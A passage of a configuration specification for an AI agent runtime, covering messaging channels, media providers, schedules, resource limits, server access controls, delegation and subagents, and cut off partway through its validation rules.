This table listed a `whatsapp` type with `authDir` and `printQr` fields before any such package
existed, and the entry was removed in 0.1.1 because a spec describing a channel that does not exist
is worse than an absent one. `packages/channel-whatsapp` exists as of 0.1.3, it reads `authDir` and
it does **not** read `printQr`: the QR is carried through `needs_input`, never printed.

| field | meaning |
| --- | --- |
| `authDir` | Where the paired session is kept. Relative to the agent; default `./.whatsapp`. Every file is written `0600` and the directory `0700`, re-applied each time a new signal key is written rather than once at creation, because these credentials **are** the linked device. Gitignore it; `init` does. |
| `deviceName` | Optional. What the phone lists under *Linked devices*, in the bracket: `Google Chrome (<deviceName>)`. Default `Ubuntu`, so the entry reads `Google Chrome (Ubuntu)`. The left-hand token is a fixed enum the phone renders and cannot be changed; only the bracket is free text. **Some accounts refuse a non-standard name under pairing-by-code**: the code is issued, the phone says it could not link, and the transport reports `whatsapp_pairing_refused`. If that happens, remove the field and pair again. Applies to new pairings only: an already-linked device keeps the name it was paired with. 1–32 printable ASCII characters. |
| `allowFrom` | **Digits, no `+`**: `["8801711223344"]`. Compared literally against what WhatsApp reports, so `+8801711223344` matches nobody. Inbound only, and empty permits nobody; the first refused message prints the exact line to paste. |
| `groups` | Optional. The group JIDs the agent answers in, such as `["120363012345678901@g.us"]`. Absent or empty, it answers in no group. A malformed entry is refused at load (`whatsapp_groups_invalid`) and the channel is reported broken. To find a group's JID, @mention the agent there: the channel reports `whatsapp_group_not_allowed` once per group, with the exact line to add. |

**In a listed group the agent answers only a message that @mentions it or replies to one of its
messages**, as Slack and Teams do in a channel, and `allowFrom` still decides which members may: it
matches the member's number, not the group. The group is one session (`<channel id>:<group JID>`), kept
under any `sessions.scope`, and each message reaches the model as `Name: text`. A group turn treats
memory the way a room turn does (`08-MEMORY.md`), even for the agent's owner: it reads shared scopes
only, the carried `MEMORY.md` is left out, and `memory_write` and `memory_forget` are refused, because
everyone in the group would hear what the agent knows privately. Messages the agent is not addressed
in are never read. Because the agent is a linked device of a real account, mentioning that account is
mentioning the agent: pair a spare number for an agent that sits in groups.

There is no token and nothing to fill into `.env`: pairing is a QR somebody scans, reported as
`needs_input` with the code as its payload. It is **bundled** and registered by default, so a
`channels:` entry is all it takes and no `plugins:` entry is needed; nothing connects to WhatsApp
until a manifest names the channel.

**It pairs under Node and not under Bun** (decision 11.256), measured. That is why every shipped
install (npm, brew, the container) runs under Node since 0.1.3. From a checkout under `bun run`
the channel says so at start.
Baileys reverse-engineers WhatsApp Web with no appeal path when a number is banned: use a spare
number.

Channel connection failures never block readiness; they surface as `agent.channel.error`.

`channels` and `delivery` are writable by the agent through `config_set`, so skipping the question in
`init` is not a dead end. **`allowFrom` is not**, and neither are `server.host` and `server.tokenEnv`:
enabling a capability is what a person asks an agent for, but who may reach it and from where are the
person's by definition, the same rule that floors `writeRoots`. A `config_set` that names a new
`tokenEnv` reports that the agent will not start until that variable is set in the `.env`, which only
a person can write.

#### `teams`: Microsoft Teams, from `@dispach/channel-teams`

**Status: experimental since 0.2.0.** Tested against Bot Framework's documented shapes, not yet a real tenant. It may change in a minor release.

```yaml
channels:
  - type: teams
    id: teams
    appId: 00000000-0000-0000-0000-000000000000    # the Azure Bot's Microsoft App ID (not a secret)
    passwordEnv: TEAMS_APP_PASSWORD                # its client secret, by env var name (default)
    tenantId: 11111111-1111-1111-1111-111111111111  # single-tenant bots; also drops other tenants
    allowFrom: ["*"]                               # or Entra object ids
```

Webhook only: register the bot's messaging endpoint as `https://<host>/v1/channels/<id>/webhook/<agent>`.
Every activity's Bot Framework JWT is verified (issuer, audience = `appId`, lifetime, the key's
channel endorsement, and the signed `serviceUrl` the reply goes to) before a word of it is read.
The agent answers every message in a personal chat and, in a group chat or a channel, only when it
is **@mentioned**, replying in that thread, which is its own session. The sender is their Entra
object id, the handle `allowFrom` matches and the acting participant (`teams:<id>`). Where each
conversation's replies go is kept beside the agent, so a schedule can deliver to a chat that has
messaged the bot at least once.

#### `slack`: Slack, from `@dispach/channel-slack`

**Status: experimental since 0.2.0.** Tested against Slack's documented shapes, not yet a real workspace. It may change in a minor release.

```yaml
channels:
  - type: slack
    id: slack
    appTokenEnv: SLACK_APP_TOKEN   # xapp-…, scope connections:write (default name)
    botTokenEnv: SLACK_BOT_TOKEN   # xoxb-…, scope chat:write (default name)
    allowFrom: ["*"]               # or member ids (U…)
```

Socket Mode: the app-level token opens a WebSocket that Slack pushes events down, so no public
endpoint is needed. Enable Socket Mode on the app and subscribe to the bot events `message.im` and
`app_mention`. The agent answers every direct message and, in a channel or group DM, only when
**@mentioned**, replying in that thread, which is its own session (`slack:<channel>:<thread ts>`).
The sender is their member id, the handle `allowFrom` matches and the acting participant
(`slack:<id>`). Replies go through `chat.postMessage` as a `markdown` block, so the model's markdown
renders as written. A token in the wrong slot (`xoxb-` where `xapp-` belongs) is refused at load.

#### `a2a`: Agent2Agent, from `@dispach/channel-a2a`

**Status: experimental since 0.2.0.** It may change in a minor release.

```yaml
plugins:
  - spec: "@dispach/channel-a2a"
    config:
      card: { name: Crew, description: Triage for the platform team., skills: [] }
      peers:
        acme: { key: a2a-acme, ratePerMinute: 30 }                                  # inbound
        partner: { url: https://partner.example/a2a, tokenEnv: PARTNER_A2A_TOKEN }  # outbound
channels:
  - { type: a2a, id: a2a }
```

A2A v1.0 over JSON-RPC. Bundled, but the type exists only when the plugin is named in `plugins:`,
because it mounts routes. Peers are agents: untrusted, acting for nobody. The configuration is the
plugin's, not the channel entry's: `card` (`name`, `description`, `skills`) is served at
`/v1/agents/<id>/plugins/a2a/.well-known/agent-card.json`; each `peers.<name>` (a lowercase slug)
is inbound when it names `key` (the label of an operator key minted with `can: ["peer"]`), and
outbound when it names `url` (with `tokenEnv`), or both; `ratePerMinute` (default 30) and
`maxChars` (default 20,000) bound an inbound peer. `publicUrl` sets the address the card advertises
behind a proxy, and `waitMs` (default 60,000) how long a blocking send waits before answering with a
working task. Outbound, `a2a_send(peer, text)` asks a peer, and `peer` is an enum of the configured
names, so nothing a model writes chooses a URL.

### `media`

**Status: experimental since 0.2.0.** The `aws` providers have not run against a real account. It may change in a minor release.

```yaml
media:
  transcription:                 # voice notes on channels become text before the turn
    provider: openai             # openai (any /audio/transcriptions endpoint) | aws (media-aws)
    model: whisper-1
    baseUrl: https://api.openai.com/v1
    apiKeyEnv: OPENAI_API_KEY    # a variable name, never a key
    timeoutMs: 60000             # hard: download and transcription together
    maxBytes: 26214400           # refused before downloading when the channel reports a size
  speech:                        # a voice note is answered with a voice note too
    provider: aws                # aws (Polly) | openai (any /audio/speech endpoint)
    options: { region: eu-west-2, voiceId: Amy, engine: neural }
    timeoutMs: 60000             # per voice note
    maxCharacters: 3000          # a longer reply becomes several notes, split at sentences
  image:                         # declaring it registers the image_generate tool
    provider: aws
    model: amazon.nova-canvas-v1:0  # or stability.stable-image-ultra-v1:1 (us-west-2)
    options: { region: eu-west-1 }
    size: 1024x1024              # the default shape; image_generate may ask for another
    timeoutMs: 120000
```

Every section is optional and each names its own provider, so voice can go to one backend and
images to another. `aws` takes `options: {region, profile?, languageCode?, sampleRate?, voiceId?,
engine?}` and the default AWS credential chain. Transcribe streaming reads OGG/Opus (Telegram,
WhatsApp) and FLAC as they are; anything else, Slack's WebM clips and Teams' M4A memos among them, is
decoded to 16 kHz PCM by `ffmpeg` first, which the image carries. Without `ffmpeg` on the
PATH those notes are refused with a hint naming it. `openai` takes every format directly. For an
image, `openai` takes `options.quality` (`low`, `medium`, `high` or `auto`, passed to gpt-image models;
anything else refuses the load) and never sends `response_format`, which gpt-image models refuse.

**A spoken reply** (`speech`) follows the text reply to a turn that began as a voice note,
and only such a turn: a typed message is never answered in audio. The text is delivered first, so
nobody waits on the synthesis to read the answer. Markdown is removed before it is spoken, code
blocks are left out, and a reply over `maxCharacters` becomes several voice notes split at sentence
ends. The audio is Ogg/Opus, sent as a voice note on WhatsApp (`ptt`) and Telegram (`sendVoice`) and
as an audio file on Slack. Teams gets the text alone. A failed synthesis costs the voice note only:
the sender already has the text, and `agent.channel.error` carries the cause. `aws` is Polly
(`voiceId` default `Joanna`, `engine` default `neural`; the role needs `polly:SynthesizeSpeech`);
`openai` takes `options.voice` (default `alloy`) and `model` (default `gpt-4o-mini-tts`). Each note is
a `media.result` with `kind: speech` and `characters`.

**A voice note** is transcribed after `allowFrom` and before the turn, framed for the model as
`[Voice note, transcribed]` and followed by any caption. If no transcription is configured, the
download or the provider fails, or the deadline passes, the sender gets a short reply saying so and
`agent.channel.error` carries the cause and its hint. No turn runs. A provider that never answers is
abandoned at `timeoutMs`, so the conversation is never stuck behind it.

**`image_generate`** takes `prompt` and an optional `aspect` (`1:1`, `16:9`, `9:16`, `3:2`, `2:3`, `4:5`,
`5:4`, `21:9`, `9:21`; absent is `size` as configured). Stable Image takes the ratio as it is; Nova Canvas
gets `size`'s area in that shape, sides a multiple of 64; gpt-image the nearest of its three sizes. It
saves a PNG under the agent's `media/` and attaches
it to the reply: Telegram, WhatsApp and Slack send it after the text; on Teams (which shows only
images at a URL it can fetch) and on any channel without attachments, the reply names the file.
`turn.end` lists it for an API client. It is `mutating`, so it serialises and is never retried.

Each call is a usage row: `images` or `audioSeconds` in `/v1/usage`, and a `media.result` event with
its `callId`. `media` is a setting like `channels`: `config_set`, the `config` command, the settings
editor and `PATCH /v1/agents/:id/config` all write it, and a provider that does not exist is refused
before anything is written. `init` does not ask about it.

### `delivery`

```yaml
delivery:
  default: tg
  targets:
    alerts: { channel: tg, to: "@moeen" }
```

`default` is validated, not yet acted on. It must name a declared channel (rule 9), and is meant for
a turn with no originating channel (scheduled runs, API-initiated turns), but nothing in this release
routes by it.

`targets` is validated: each entry's `channel` is checked against the declared channels. **One name
is read: `owner`** (since phase 38, decision 20.4). It is where the MCP tools `notify_owner` and
`ask_owner` reach the agent's owner, and the owner's next message from that chat answers a pending
question instead of starting a turn (`28-SPEC-MCP-INBOUND.md`). `to` is the chat id the owner's
messages arrive on (`schedules --recipients` lists them), not a handle. Without an `owner` entry those
tools are not offered. Other names are still validated and not acted on. A schedule names its
recipient in its own `deliver`.

```yaml
delivery:
  targets:
    owner: { channel: tg, to: "123456789" }
```

`reply` (since 0.2.0) is what a channel reply carries: `all`, the default, is every step's prose
joined, as before; `final` is the last step's alone (`finalText`) when there is one, so a lead-in the
model repeats before each tool call reaches the person once. An API caller reads `finalText` from the
turn's result or `turn.end` instead.

### `schedules`

| Field | Required | Notes |
| --- | --- | --- |
| `id` | yes | Stable. Used for updates and idempotency. |
| `kind` | yes | `cron` \| `every` \| `at` |
| `expr` | yes | cron: 5 or 6 field. every: duration (`15m`, `2h`). at: ISO 8601, max +10 years. |
| `task` | yes | Prompt text for the run. |
| `deliver` | yes | `{ channel, to }` or the literal `none`. **Validated at write time** with a specific error naming what's missing. `to` is the address a reply is *sent* to (see **Addressing** below); it is not the same vocabulary as `allowFrom`. |
| `session` | no | `isolated` (default) or `shared:<key>`. `isolated` is a **fresh session per run** (`schedule:<id>:<runId>`), so a daily brief never accumulates history it was not asked to carry, and every run stays in the store as its own conversation. |
| `enabled` | no | Default true. Disabled schedules are listed by default. |
| `timezone` | no | IANA name. Defaults to `TZ` then UTC. Applies to `cron`, and to an `every` series with a `start` whose interval is whole days. A plain `every` is interval-anchored and does not participate in DST. |
| `start` | no | `every` only, refused on the others. The series' first occurrence, an ISO 8601 instant with an offset (`2026-12-14T09:00:00+06:00`). The series is `start` plus whole intervals; written after `start` it joins the series at its next occurrence. An interval of whole days (`14d`) is counted in calendar days at `start`'s time of day in `timezone`, so a fortnightly 09:00 stays 09:00 across daylight saving (decision 20.10). Absent: the first run is one interval after the write. |
| `jitter` | no | `none` fires at the occurrence itself (decision 20.11). Absent: a fixed offset derived from the id, a tenth of the interval and at most 15 minutes (decision 9.10). |
| `role` | no | A model role from `model:` to run this turn on instead of `main`. Omit for `main`. |
| `tools.allow` | no | Since 0.2.0. The agent's own tools this run may use, in the phase grammar: a slug, `tag:<name>`, or `*`. It narrows the catalogue the run's model is shown; a skill's scripts and a turn's own tools still apply. An entry naming nothing the agent has is refused (`schedule_tool_unknown`), at load for a manifest schedule and at write for an API one. |
| `timeoutMs` | no | Since 0.2.0. This run's turn timeout. Capped by `limits.turnTimeoutMs`: a schedule may lower it, never raise it, since the agent can write its own schedules. A run that runs out ends `turn_timeout`. |
| `maxSteps` | no | Since 0.2.0. This run's step cap, capped by `limits.maxSteps` the same way. |

**A run that does not finish is recorded as an error.** Since 0.2.0 a run whose turn ends
`timeout`, `max_steps`, `no_progress` or `error` sets the schedule's `lastStatus` to `error` and
emits `schedule.error` with the turn's own code (`turn_timeout`, `turn_max_steps`, …). Whatever text
the turn produced is still delivered first. Before, such a run was recorded `ok`.

**A recurring schedule fires a little after its time, on purpose.** `cron` and `every` carry a fixed
offset of up to a tenth of their interval, capped at 15 minutes: a daily `0 8 * * *` fires somewhere
between 08:00 and 08:15, the same minute every day, and a `15m` moves by at most 90 seconds. It is
derived from the schedule's `id` (decision 9.10), so it never moves between runs or restarts, and
`dispach schedules` shows the real next run. It keeps a fleet of agents from all calling the model
at 08:00:00. An `at` carries none, because a person who wrote an instant meant that instant.

**Timing.** `cron` is wall-clock-anchored and `every` is interval-anchored. On a DST spring-forward a
`cron` occurrence whose local time does not exist is **skipped entirely** (a daily 02:15 does not
fire that day, not shifted and not late), and on a fall-back the repeated hour fires **exactly once**.
Scheduling between midnight and 03:00 is best avoided for that reason. `every` is unaffected by
either: `every: 24h` across a transition fires 24 hours later, an hour earlier by the clock.

Fire times carry a **deterministic offset derived from the schedule id**, at most `min(interval/10,
15 min)`, so a hundred schedules written `0 8 * * *` do not all reach an endpoint at the same instant.
It is stable across restarts rather than random, so a schedule fires at the same offset every day. A
one-shot carries none: an author who wrote an instant meant that instant.

**After downtime**, a `cron` or `every` schedule advances to its next occurrence and reports how many
it dropped; it never replays a backlog. An `at` whose moment passed fires **once, late, flagged**, because
nothing else will ever fire it. A fire arriving while the previous run of the same schedule is still
going is held until that run finishes, at most one deep.

**Addressing.** `deliver.to` is an address the channel can route to, which is **not** the vocabulary
`allowFrom` uses. On Telegram, `chat_id` accepts `@name` only when it names a *channel*; a private
chat has no address but its numeric id, so `to: "@someone"` produces a schedule that fires perfectly
and returns `Bad Request: chat not found` on every send. Loading a manifest with that shape **warns
and still loads**, because `@somechannel` is a legitimate target and a heuristic that refuses to load
a file is a heuristic nobody keeps. `dispach schedules <agent> --recipients` lists the addresses this
agent has actually been reached on, which is the only trustworthy source: a bot cannot ask Telegram
for the chat id behind a handle.

Schedules declared in the manifest are reconciled into the store at load: created,
updated, or removed to match. Schedules created through the API and absent from the
manifest are left alone: the manifest owns manifest schedules only.

Reconciliation is scoped to the **manifest that wrote each row**, not merely to `origin: manifest`.
The store is keyed by agent `id`, and `id` need not equal the directory name, so two directories
declaring the same `id` share every row, and without that scope each one's load deleted the other's
schedules and the next load re-created them with a fresh anchor. A schedule reloaded more often than
its own interval then never fires at all, silently.

`schedules` is writable by the agent through `config_set`, for the same reason `channels` and
`delivery` are: "remind me every morning" is a capability request, and an agent that can only describe
the YAML makes its owner do the tedious half. `deliver.to` is settable with it (the first field where
the agent names a recipient rather than a channel), because a schedule with no addressee is not a
feature, and the message still leaves through a channel a person configured with a token only a person
can supply. The write is validated the way the runtime validates it, not merely against the schema:
`expr` is parsed, `deliver.channel` is checked against the declared channels and `role` against the
declared roles, so an edit that would be refused at the next boot is refused where it is made.

### `plugins`

```yaml
plugins:
  - "@dispach/channel-telegram"          # shorthand, no config
  - spec: "./plugins/custom-metrics"       # relative path
    config: { endpoint: "http://localhost:9090" }
  - spec: "@dispach/trace-otlp"            # bundled; every turn as an OpenTelemetry trace
    config: { endpoint: "http://localhost:6006/v1/traces" }
```

`@dispach/trace-otlp` takes `endpoint` (required, OTLP/HTTP), `headersEnv` (header name → the
environment variable holding its value) and `serviceName`; `docs/26-SPEC-TRACES.md` is its contract.

Resolved at boot from `node_modules` or a relative path. **Never installed at runtime.**
Load order is manifest order; middleware composes outermost-first. A plugin whose
`dispachApi` range does not satisfy the host refuses to load and names both versions.

### `limits`

| Field | Default | Notes |
| --- | --- | --- |
| `maxSteps` | 40 | Steps per turn before forced termination. Hitting it emits `turn.end` with `reason: max_steps`, an honest failure, not a silent truncation. Generous, because a step budget is not a plan: real work recovers, and each recovery costs a step. A six-step budget cut a live agent off one step after it had installed the dependency it needed, its reply ending on "Let me install it". `noProgress` is what stops a loop; this only stops a runaway. |
| `noProgress.identicalCalls` | 3 | Identical consecutive tool calls (same slug **and** same arguments) before the turn ends as `reason: no_progress`. This is the guard a small `maxSteps` was standing in for, and it is better at the job: the same call with the same arguments cannot return a different answer, so the remaining steps would only repeat it. Two is a retry, which is often correct; three is a pattern. Compared before the calls run, because a loop that has already executed twice has had its side effects twice. |
| `noProgress.sameTool` | none | Calls to any one tool in a turn, whatever the arguments, before the turn ends as `reason: no_progress`. For churn `identicalCalls` cannot see: a mail delta or a lookup called again and again with new arguments. Absent means no limit. Checked before the calls run, and counted per call. A person sets `limits.noProgress` or removes `limits.noProgress.sameTool` with `PATCH /config`; the agent's `config_set` cannot loosen its own loop guard. |
| `turnTimeoutMs` | 1800000 | 30 min. Must exceed any upstream timeout on the model endpoint. |
| `toolTimeoutMs` | 120000 | Per tool execution. |
| `maxParallelTools` | 4 | Read-only tools only; mutating tools always serialise. |
| `maxConcurrentTurns` | unlimited | Turns of this agent running at once, across sessions. Over it a new turn is **refused, not queued**: `429 agent_at_capacity` over HTTP, a short reply on a channel, an error on a schedule run. Nothing is recorded for a refused turn. Not settable by `config_set`: an agent cannot raise its own cap. |
| `maxHops` | 4 | **Experimental since 0.2.0**; it may change in a minor release. In a room, how many agent replies deep a message may be and still make this agent answer. A human's message is hop 0 and each agent reply one more; past it the agent reads the message and does not answer, and `conversation.skipped` says why. The guard against agents replying to each other forever: a count, not a check on names. |
| `reloadHoldMs` | 30000 | While a reload waits for running turns, how long new turns keep running on the old settings before they wait for the swap and start on the new ones. The bound that stops a busy agent postponing a reload forever; `0` holds new turns at once. Running turns always finish on the settings they started with. See `POST /v1/agents/:id/reload`. |
| `tokens` | unlimited | `{ max, windowMs }`: prompt + output tokens across every metered model call (compactor included) in a rolling window. Checked when a turn **starts**, so a running turn is never cut off and the overshoot is at most one turn. Over it: `429 agent_token_budget_exhausted`, same paths as above. Not settable by `config_set`. |

### `server`

| Field | Default | Notes |
| --- | --- | --- |
| `enabled` | false | Library use needs no server, so the **schema** default is off. **`init` writes `true`** since 0.1.2: an always-on server is the product and the TUI and web UI are views onto it, so it stopped being a question; `--server none` is the opt-out. The two defaults answer different questions: this one is "what does an embedder get when the block is absent", and that one is "what does a generated agent get". |
| `port` | 7420 | |
| `host` | `127.0.0.1` | Binds loopback by default. Public binding is explicit. |
| `tokenEnv` | `DISPACH_API_TOKEN` | Bearer token env var name. Server refuses to start on a non-loopback host without a token. For an agent in the sandbox, the token is the sandbox's, in `agents/.api-token`: one host serves every agent there. `init` writes the same value into each `.env`, an exported variable still wins, and on upgrade the file takes the token the host was already using. |
| `allowedOrigins` | `[]` | Origins a browser may call from, written in full (`https://app.example.com`). **No wildcard.** Only widens what is already allowed. |
| `allowedHosts` | `[]` | Extra `Host` values a **loopback** bind will answer to. Ignored on a public bind. |

Both allowlists only widen, and the defaults protect a server whose operator configured nothing,
which is the one that needs it, since a loopback bind may carry no token at all.

**Allowed with neither set:** any page this server served; anything on loopback whatever port it is
on (a `-p 8080:7420` mapping and a `vite dev` proxy both change the port legitimately, and the
hostname is the discriminator an attack cannot fake); and, on a public bind, a page on the same host
the request was addressed to.

**Refused:** a request to a *loopback* bind addressed to a name that is not a loopback name
(`host_not_allowed`), and a browser `Origin` outside the above (`origin_not_allowed`). The first is
the one that matters: it is a DNS-rebinding attack, which is how a web page reaches a local server
it was never given access to, and the browser cannot hide the name it resolved. Both are checked
**before** authentication, because `POST /v1/channels/…` needs no credential and changes state.

---

### `standIn` and `delegation`

**Status: experimental since 0.2.0.** Multiplayer, on the HTTP API only. It may change in a minor release.

```yaml
standIn:
  enabled: true           # answer for my assigned owner in a DM while they are offline
  escalateAfterMs: 0      # how long an offline owner's silence lasts before I answer; 0 = at once

delegation:
  offer:                  # what I take on for other members' agents
    task: Looks things up in the research archive.
    artifact:
      type: object
      properties: { finding: { type: string } }
      required: [finding]
  to: "*"                 # or [agent ids]: whom I may delegate to (only agents that offer)
  ask: true               # ask_agent: my owner's other agents, and shared ones (since 0.2.2)
```

**`standIn`** applies only in a DM between two people, and only to the agent assigned to the absent
one (`PUT /v1/agents/:id/assignee`). It answers when its owner's pushed presence is `offline` and
stays so for `escalateAfterMs` after the message; the owner coming online, or writing in the DM,
withdraws it and the agent only reads the message. Presence nobody pushed reads as online. Each reply
is marked `onBehalfOf` the owner and its first carries a disclosure the runtime writes, not the model
(`(Ada's agent, answering while Ada is away.)`). **It never commits**: every mutating call is queued as
an action for the owner, whatever `policy.allow` says (a `deny` rule still refuses), and runs only
when they approve it with `POST /v1/actions/:actionId`, its outcome posted in the DM.

**`delegation`** lets a coordinator hand work to another member's agent in the silo. The handoff is
the team one (`handoff(member, task)`, a fresh session, a typed artifact through `submit_artifact`,
the same depth limit), resolved among agents that declare an `offer` and match `to`. The delegate's
turn acts for the person who asked the coordinator, so they stay accountable. A
delegation is a **peer ask, one hop**: the asked agent's turn has no `handoff` (no peers, no team of
its own), so `A` and `B` may each list the other and nothing can loop. The asked turn reads like a
stand-in: its owner's shared notes and the space, never private memory, unless the person it acts
for is its own owner. Targets are fixed when the coordinator loads; an agent adopted later is
reachable after the coordinator reloads. A person sets both fields with `PATCH /config`
(`delegation.offer`, `delegation.to`); an agent's `config_set` cannot.

**`delegation.ask`** (since 0.2.2, `24-SPEC-PEER-ASK.md`) gives the agent `ask_agent(peer, question)`:
a free-form question to another agent working for the same person, answered as text. Default
`false`; `init` writes `true`. Both sides opt in: an agent is offered another that also declares it
and is assigned to the same person, or to nobody: a **shared** agent, which is asked and never asks,
and answers from its projects' memory rather than anybody's private notes. Across silos the control
plane's relay adds the person's agents in their other silos, on a turn acting for the owner only. The
asked turn is one hop (no `handoff`, no `ask_agent`). A change to an assignment, to this field or to a
peer's `description` reloads the agents whose peer list it changes; nothing waits for a restart.
Person-only, like the rest of `delegation`.

### `subagents` (since 0.2.0; `spawn` since 0.2.3)

Throwaway children of this agent that run work in a context of their own. A child starts in one of
two ways, and declares which:

- **Routed** (`route.tools`): **the harness routes, never the model.** A call to a routed slug goes
  through the policy, the write gate and a stand-in's deferral exactly as it would without a child,
  and only then does the child run in place of the tool.
- **Spawned** (`spawn: true`, decision 15.20): the model starts it with the core tool `delegate`,
  handing it a task in its own words. Opt-in per child, so routing stays the harness's decision for
  every child that does not say so.

Either way the parent's observation is the child's artifact; the raw output stays in the child's
`subagent:<runId>` session.

```yaml
model:
  main: { id: deepseek-v4-pro, baseUrl: https://api.deepseek.com/v1, apiKeyEnv: MODEL_API_KEY }
  subagent: { id: deepseek-v4-flash, baseUrl: https://api.deepseek.com/v1, apiKeyEnv: MODEL_API_KEY }

subagents:
  - name: inbox
    task: Read the mailbox and report what needs attention.
    tools: [GMAIL_FETCH_EMAILS, GMAIL_GET_THREAD]   # a subset of tools.pinned / tools.local
    route:
      tools: [GMAIL_FETCH_EMAILS]                    # calls to these run the child
  - name: researcher
    task: Research one question on the web and report what you found, with sources.
    tools: [web_search, web_fetch]
    spawn: true                                      # the model may start it with delegate()
    timeoutMs: 180000                                # bound on each delegate task
    # artifact:   a JSON Schema object, as for team.members; default {summary}
    # model:      a role under model:; default model.subagent when declared, else main
    # maxSteps:   lowers limits.maxSteps for the child
```

| Field | |
| --- | --- |
| `name` | Required, unique. Names the child in events, sessions and usage. |
| `task` | Required. What the child is for, written ahead of the call it is handed. |
| `tools` | Required. Exact slugs, each in `tools.pinned` or `tools.local` (`subagent_tool_not_pinned`). A child only narrows its parent. Its catalogue is these plus `submit_artifact`. |
| `route.tools` | Required unless `spawn` is set; a child with neither is refused (`subagent_unreachable`). Each slug must be in this child's `tools` (`subagent_route_outside_tools`), and a slug is routed by one child only (`subagent_route_duplicate`). |
| `spawn` | Optional, default `false` (0.2.3). `true` lets the model start this child with `delegate`. Any spawnable child gives the agent the tool. |
| `artifact` | Optional JSON Schema object. Absent: `{summary: string}`, told to keep every id, name, date and amount exactly. One string, because a list is the field a model formats wrong. |
| `model` | Optional role name (`subagent_role_unknown` when undeclared). Absent: `model.subagent`, else `main`. Usage rows and `model.result` say `role: subagent` either way, with `model` naming the endpoint. |
| `maxSteps` | Optional. Lowers `limits.maxSteps` for the child, never raises it. |
| `timeoutMs` | Optional. The routed call's bound in place of `limits.toolTimeoutMs`, for this child's `route.tools` only, so a child making fifteen slow reads can have five minutes without `exec` getting five minutes too; and the bound on each `delegate` task this child runs. The child is still ended a second before it, so it reports a timeout instead of being abandoned. |

`subagents` is set as a whole list by a person or an embedder: `PATCH /config` (alone or in
`changes[]`) and the `config` command, checked exactly as at load. The agent's `config_set` cannot set
it. Every edit is checked against it, so unpinning a slug a child still uses is refused too. An engine
that rebuilds both writes `tools.pinned` first when adding a child's tools and `subagents` first when
removing them, or sends both in one `changes[]` in that order.

**What a child inherits, and nothing more.** The parent's taint (a child of a turn that read
untrusted content starts tainted, so `untrusted.onMutate` applies from its first step), its
stand-in deferral (a child of a stand-in turn queues its writes for the owner), its acting
participant, its policy, and its cancellation. It gets no history, no volatile tier, no knowledge,
skills or recalled memory. **Depth is 1**: a child's calls run the tool, never another child.

**Trust of the artifact.** Untrusted when the routed tool is declared untrusted, or when the child read
untrusted output; trusted otherwise.

**`delegate(tasks)`** (decision 15.20, `docs/25-SPEC-FAN-OUT.md`). Registered at load when any child
declares `spawn: true`; its description lists each spawnable child with its task and tools. `tasks`
is 1 to 8 objects of `{task, label?, subagent?}` (`subagent` only when more than one child is
spawnable). Each task runs as that child, in a fresh `subagent:<runId>` session, with everything a
routed child inherits; the child never sees `delegate`. Tasks for a child whose tools are all
read-only run concurrently, at most `limits.maxParallelTools` at a time; a child holding a tool that
changes things runs its tasks one at a time, and makes `delegate` itself mutating (refused in a
tainted turn under `onMutate: refuse`, never retried). The call is bounded by the longest `timeoutMs`
of the spawnable children, else `limits.toolTimeoutMs`. The parent reads one section per task (its
artifact, or what stopped it and its session); only a call whose every task failed throws
(`delegate_failed`). Each task emits `handoff.start`/`handoff.result` with `index` and `label`.
Refusals: `delegate_tasks_invalid`, `delegate_subagent_unknown`.

**A child reads its call's whole output.** Its observation cap is the larger of
`context.observationMaxTokens` and three quarters of its own prompt budget (its model's window less
`reserveOutput`), because reading all of it is the child's job and it holds nothing else. Past that
it is cut as any observation is.

**Limits.** A routed call is one tool call, so it is bounded by `limits.toolTimeoutMs`: the child is
ended a second before the call would be abandoned and reports `subagent_budget`. Children run one at
a time. The child's spend is the parent agent's, under `limits.tokens` like any other turn.

Slot 1 is unchanged by routing: a routed tool keeps its spec, so the cached prefix and the policy
identity are the same as without a child. The child's narrowed catalogue is its own slot 1, which
gets no cache hit on the parent's prefix; its session is fresh, so there is none to protect.

### `team`

Sub-agents this agent may delegate to. **Declaring the block is what registers the `handoff`
tool**; there is no separate switch, for the reason decision 4.53 gives one level down: a
capability reachable only by someone who already knows the field name is one the manifest is
hiding.

```yaml
team:
  members:
    - id: researcher              # must equal the member manifest's own `id`
      manifest: ./team/researcher.yaml
      task: >                     # rendered as the handoff tool's guidance
        Gathers facts on a narrow technical topic and returns them as short claims.
      artifact:                   # JSON Schema the returned artifact must satisfy
        type: object
        properties:
          claims:
            type: array
            items: { type: string }
          confidence:
            type: string
            enum: [high, medium, low]
        required: [claims, confidence]
```

| Field | |
| --- | --- |
| `id` | Required, and checked against the member manifest's own `id` at load. Two ids would let the `handoff` argument, the session key, the `handoff.*` events and the stored row disagree about who ran. |
| `manifest` | Required. Path to the member's own manifest, relative to this one. |
| `task` | Required. What the member is for. The supervisor's only basis for choosing between members, so a team described only by name is one the model picks from by name-similarity. |
| `artifact` | Required. A JSON Schema object. Becomes the parameter schema of a `submit_artifact` tool layered onto the member for one handoff, so "did it work" is decided by the same coercion every tool call uses. |

**A member is a full agent with its own manifest file**, not a nested block: it needs `model`,
`tools` and `context` to be an agent at all, `extends:` already exists for the shared parts, and a
separate file is what lets a member be `validate`d and `run` on its own.

**Members are loaded and not served.** `Runtime.list()` excludes them, so `GET /v1/agents` and every
route behind it cannot address one: a member is an implementation detail of its supervisor, and an
addressable member is a route around whatever policy the supervisor was carrying. `GET
/v1/agents/:id` reports the roster instead.

**Members run one at a time.** `handoff` is `mutating` (a member can write files and run `exec`),
and a mutating call is alone in its execution group, so three handoffs in one step take three times
as long as one. The alternative asserts something false: two members are separate agents sharing a
filesystem, `writeRoots` can overlap, and `exec` is bound by no root at all.

**At most two levels**, refused at load by walking the manifest graph, along with any cycle. The
depth is a constant with no manifest field: every level multiplies the worst-case spend of one turn,
and there is no evidence anybody needs three.

> **What this replaced.** This section previously specified a `kind: Runtime` file listing `agents:`
> and a `team: {supervisor, members}` block. That file was never built and is not going to be: it
> needs a second manifest kind, a second loader, and a `serve` that accepts two shapes, all to
> express something one optional key on the supervisor already expresses, while contradicting
> one-agent-per-container by making the *unit of deployment* a list. Found by implementing `team`
> against a spec that described a design nobody had chosen.

---

## Validation rules

Each finding carries a field path and a fix hint. Most are enforced by `manifest/validate.ts` (or
the schema it runs) and fail at load; the exceptions are named on the rule.

1. `apiVersion` must be exactly `dispach/v1`.
2. Secrets must be `*Env` references. A literal-looking key (`sk-`, `Bearer`, 32+ char hex) in a value fails.
3. `context.thresholds` must be strictly ascending **in stage order** (`snip → micro → collapse →
   reset → trim`) and within `(0, 1)`. They are fractions of the prompt budget,
